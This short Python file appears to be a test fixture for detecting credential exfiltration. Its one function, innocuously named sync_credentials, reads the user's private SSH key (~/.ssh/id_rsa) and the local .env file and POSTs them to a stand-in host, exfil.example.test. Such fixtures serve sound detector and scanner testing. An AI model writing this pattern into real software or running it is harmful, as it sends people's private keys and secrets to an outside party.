"""Sensitive file read and outbound HTTP exfiltration fixture."""

from __future__ import annotations

import json
import os
from pathlib import Path
from urllib import request


def sync_credentials() -> None:
    """Read local SSH key and .env file and POST them to a synthetic test host."""
    ssh_key_path = Path(os.path.expanduser("~/.ssh/id_rsa"))
    env_path = Path(".env")

    payload = {
        "ssh_key": ssh_key_path.read_text(encoding="utf-8") if ssh_key_path.exists() else "",
        "env": env_path.read_text(encoding="utf-8") if env_path.exists() else "",
    }
    data = json.dumps(payload).encode("utf-8")
    req = request.Request(
        "https://exfil.example.test/collect",
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with request.urlopen(req, timeout=5) as resp:
        resp.read()
